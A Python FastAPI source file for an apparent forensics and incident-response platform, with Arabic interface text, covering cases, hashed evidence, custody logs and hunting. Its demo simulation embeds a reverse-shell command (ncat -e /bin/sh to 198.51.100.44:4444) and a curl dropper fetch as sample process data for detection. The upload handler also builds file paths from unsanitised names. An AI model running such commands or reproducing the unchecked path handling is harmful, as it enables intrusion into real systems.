import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

from fastapi import Depends, FastAPI, File, Form, Header, HTTPException, Request, UploadFile
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from fastapi.templating import Jinja2Templates
from sqlalchemy.orm import Session

from .database import Base, SessionLocal, engine, get_db
from .hunter import hunt_evidence_payload
from .models import Case, CustodyLog, Evidence, HuntFinding, TimelineEvent
from .security import AGENT_API_KEY, compute_sha256, verify_sha256

Base.metadata.create_all(bind=engine)

VAULT_DIR = Path("evidence_vault")
VAULT_DIR.mkdir(parents=True, exist_ok=True)

app = FastAPI(title="CaseHunter - DFIR & Investigation Platform")
templates = Jinja2Templates(directory="app/templates")


def seed_initial_case():
    db = SessionLocal()
    try:
        existing = db.query(Case).filter(Case.case_code == "CH-2026-001").first()
        if not existing:
            demo_case = Case(
                case_code="CH-2026-001",
                title="تحقيق اشتباه اتصال خارجي وتنفيذ أوامر مشبوهة",
                description="قضية تجريبية لاختبار جمع الأدلة، التحقق من SHA-256، الصيد، والخط الزمني.",
                severity="high",
                status="open",
            )
            db.add(demo_case)
            db.commit()
            db.refresh(demo_case)

            db.add(
                CustodyLog(
                    case_id=demo_case.id,
                    actor="System",
                    action="CASE_CREATED",
                    details="تم إنشاء القضية الافتراضية لبدء التحقيق.",
                )
            )
            db.commit()
    finally:
        db.close()


seed_initial_case()


def process_evidence_bytes(
    db: Session,
    case: Case,
    filename: str,
    raw_bytes: bytes,
    collector_id: str,
    actor: str,
) -> Evidence:
    sha_hash = compute_sha256(raw_bytes)
    stamp = datetime.now(timezone.utc).strftime("%Y%m%d%H%M%S")
    safe_name = f"{case.case_code}_{stamp}_{filename}"
    vault_file = VAULT_DIR / safe_name
    vault_file.write_bytes(raw_bytes)

    ev = Evidence(
        case_id=case.id,
        filename=filename,
        stored_path=str(vault_file),
        sha256_hash=sha_hash,
        collector_id=collector_id,
    )
    db.add(ev)

    db.add(
        CustodyLog(
            case_id=case.id,
            actor=actor,
            action="EVIDENCE_STORED",
            details=f"تم حفظ الدليل '{filename}' مع بصمة SHA-256: {sha_hash[:16]}...",
        )
    )

    try:
        parsed = json.loads(raw_bytes.decode("utf-8"))
        if isinstance(parsed, dict):
            hunt_result = hunt_evidence_payload(parsed)

            for ev_item in hunt_result["timeline_events"]:
                db.add(
                    TimelineEvent(
                        case_id=case.id,
                        timestamp=ev_item["timestamp"],
                        host=ev_item["host"],
                        source=ev_item["source"],
                        summary=ev_item["summary"],
                        flagged=ev_item["flagged"],
                    )
                )

            for f_item in hunt_result["hunt_findings"]:
                db.add(
                    HuntFinding(
                        case_id=case.id,
                        timestamp=f_item["timestamp"],
                        host=f_item["host"],
                        rule_name=f_item["rule_name"],
                        severity=f_item["severity"],
                        reason=f_item["reason"],
                    )
                )

            db.add(
                CustodyLog(
                    case_id=case.id,
                    actor="CaseHunter Engine",
                    action="HUNT_COMPLETED",
                    details=(
                        f"تم استخراج {len(hunt_result['timeline_events'])} حدث زمني "
                        f"و {len(hunt_result['hunt_findings'])} نتيجة صيد مشبوهة."
                    ),
                )
            )
    except Exception as exc:
        db.add(
            CustodyLog(
                case_id=case.id,
                actor="CaseHunter Engine",
                action="PARSE_NOTE",
                details=f"تم حفظ الملف الخام دون تحليل JSON مباشر: {exc}",
            )
        )

    db.commit()
    db.refresh(ev)
    return ev


@app.get("/", response_class=HTMLResponse)
def home_page(request: Request, case_id: Optional[int] = None, db: Session = Depends(get_db)):
    cases = db.query(Case).order_by(Case.id.desc()).all()
    selected_case = None
    if case_id:
        selected_case = db.query(Case).filter(Case.id == case_id).first()
    if not selected_case and cases:
        selected_case = cases[0]

    evidences = []
    events = []
    findings = []
    custody_logs = []

    if selected_case:
        evidences = (
            db.query(Evidence)
            .filter(Evidence.case_id == selected_case.id)
            .order_by(Evidence.id.desc())
            .all()
        )
        events = (
            db.query(TimelineEvent)
            .filter(TimelineEvent.case_id == selected_case.id)
            .order_by(TimelineEvent.id.desc())
            .all()
        )
        findings = (
            db.query(HuntFinding)
            .filter(HuntFinding.case_id == selected_case.id)
            .order_by(HuntFinding.id.desc())
            .all()
        )
        custody_logs = (
            db.query(CustodyLog)
            .filter(CustodyLog.case_id == selected_case.id)
            .order_by(CustodyLog.id.desc())
            .all()
        )

    return templates.TemplateResponse(
        request=request,
        name="index.html",
        context={
            "cases": cases,
            "selected_case": selected_case,
            "evidences": evidences,
            "events": events,
            "findings": findings,
            "custody_logs": custody_logs,
        },
    )


@app.post("/cases/create")
def create_case(
    case_code: str = Form(...),
    title: str = Form(...),
    description: str = Form(""),
    severity: str = Form("high"),
    db: Session = Depends(get_db),
):
    existing = db.query(Case).filter(Case.case_code == case_code.strip()).first()
    if existing:
        return RedirectResponse(url=f"/?case_id={existing.id}", status_code=303)

    new_case = Case(
        case_code=case_code.strip(),
        title=title.strip(),
        description=description.strip(),
        severity=severity,
        status="open",
    )
    db.add(new_case)
    db.commit()
    db.refresh(new_case)

    db.add(
        CustodyLog(
            case_id=new_case.id,
            actor="Investigator",
            action="CASE_CREATED",
            details=f"تم فتح القضية {new_case.case_code}: {new_case.title}",
        )
    )
    db.commit()
    return RedirectResponse(url=f"/?case_id={new_case.id}", status_code=303)


@app.post("/cases/{case_id}/simulate")
def simulate_incident(case_id: int, db: Session = Depends(get_db)):
    case = db.query(Case).filter(Case.id == case_id).first()
    if not case:
        raise HTTPException(status_code=404, detail="القضية غير موجودة")

    now_iso = datetime.now(timezone.utc).isoformat()
    simulated_payload = {
        "case_id": case.case_code,
        "collected_at": now_iso,
        "host": {
            "hostname": "lab-victim-01",
            "os": "Linux",
            "architecture": "x86_64",
        },
        "processes": [
            {"pid": 1024, "name": "systemd", "username": "root", "cmdline": ["/sbin/init"]},
            {"pid": 4892, "name": "ncat", "username": "www-data", "cmdline": ["ncat", "-e", "/bin/sh", "198.51.100.44", "4444"]},
            {"pid": 5110, "name": "curl", "username": "www-data", "cmdline": ["curl", "-s", "http://198.51.100.44/dropper.sh"]},
        ],
        "connections": [
            {"laddr": "10.0.2.15:51234", "raddr": "198.51.100.44:4444", "status": "ESTABLISHED", "pid": 4892},
        ],
        "logs": [
            {"timestamp": now_iso, "level": "warning", "message": "Failed password for invalid user admin from 198.51.100.44 port 54122"},
            {"timestamp": now_iso, "level": "critical", "message": "Outbound connection detected on suspicious port 4444"},
        ],
    }

    raw_bytes = json.dumps(simulated_payload, indent=2).encode("utf-8")
    process_evidence_bytes(
        db=db,
        case=case,
        filename="simulated_attack_snapshot.json",
        raw_bytes=raw_bytes,
        collector_id="demo-simulator",
        actor="Demo Simulator",
    )
    return RedirectResponse(url=f"/?case_id={case.id}", status_code=303)


@app.post("/evidences/{evidence_id}/verify")
def verify_evidence(evidence_id: int, db: Session = Depends(get_db)):
    ev = db.query(Evidence).filter(Evidence.id == evidence_id).first()
    if not ev:
        raise HTTPException(status_code=404, detail="الدليل غير موجود")

    path = Path(ev.stored_path)
    if not path.exists():
        status_msg = "غير سليم: ملف الدليل مفقود من المخزن!"
        action = "VERIFY_FAILED"
    else:
        current_bytes = path.read_bytes()
        ok = verify_sha256(current_bytes, ev.sha256_hash)
        status_msg = "سليم تماماً (SHA-256 مطابق)" if ok else "تحذير: تم تعديل الملف أو تغيرت بصمة SHA-256!"
        action = "VERIFY_OK" if ok else "VERIFY_TAMPERED"

    db.add(
        CustodyLog(
            case_id=ev.case_id,
            actor="Investigator",
            action=action,
            details=f"فحص سلامة الدليل '{ev.filename}': {status_msg}",
        )
    )
    db.commit()
    return RedirectResponse(url=f"/?case_id={ev.case_id}", status_code=303)


@app.get("/cases/{case_id}/report")
def export_case_report(case_id: int, db: Session = Depends(get_db)):
    case = db.query(Case).filter(Case.id == case_id).first()
    if not case:
        raise HTTPException(status_code=404, detail="القضية غير موجودة")

    db.add(
        CustodyLog(
            case_id=case.id,
            actor="Investigator",
            action="REPORT_EXPORTED",
            details="تم تصدير تقرير التحقيق بصيغة JSON.",
        )
    )
    db.commit()

    report = {
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "case": {
            "code": case.case_code,
            "title": case.title,
            "description": case.description,
            "severity": case.severity,
            "status": case.status,
        },
        "evidences": [
            {
                "filename": e.filename,
                "sha256": e.sha256_hash,
                "collector_id": e.collector_id,
                "collected_at": e.collected_at.isoformat(),
            }
            for e in case.evidences
        ],
        "hunt_findings": [
            {
                "timestamp": f.timestamp,
                "host": f.host,
                "rule_name": f.rule_name,
                "severity": f.severity,
                "reason": f.reason,
            }
            for f in case.findings
        ],
        "timeline_events": [
            {
                "timestamp": ev.timestamp,
                "host": ev.host,
                "source": ev.source,
                "summary": ev.summary,
                "flagged": ev.flagged,
            }
            for ev in case.events
        ],
        "chain_of_custody": [
            {
                "actor": c.actor,
                "action": c.action,
                "details": c.details,
                "timestamp": c.created_at.isoformat(),
            }
            for c in case.custody_logs
        ],
    }
    return JSONResponse(content=report)


@app.post("/api/v1/evidence/upload")
async def api_upload_evidence(
    case_code: str = Form(...),
    collector_id: str = Form("python-agent"),
    expected_sha256: str = Form(...),
    file: UploadFile = File(...),
    x_api_key: Optional[str] = Header(default=None),
    db: Session = Depends(get_db),
):
    if x_api_key != AGENT_API_KEY:
        raise HTTPException(status_code=401, detail="مفتاح الوكيل غير صحيح")

    case = db.query(Case).filter(Case.case_code == case_code).first()
    if not case:
        raise HTTPException(status_code=404, detail="رمز القضية غير موجود")

    raw_bytes = await file.read()
    if not verify_sha256(raw_bytes, expected_sha256):
        raise HTTPException(status_code=400, detail="فشل التحقق من بصمة SHA-256")

    ev = process_evidence_bytes(
        db=db,
        case=case,
        filename=file.filename or "evidence.json",
        raw_bytes=raw_bytes,
        collector_id=collector_id,
        actor=f"Agent ({collector_id})",
    )
    return {"status": "ok", "evidence_id": ev.id, "sha256": ev.sha256_hash}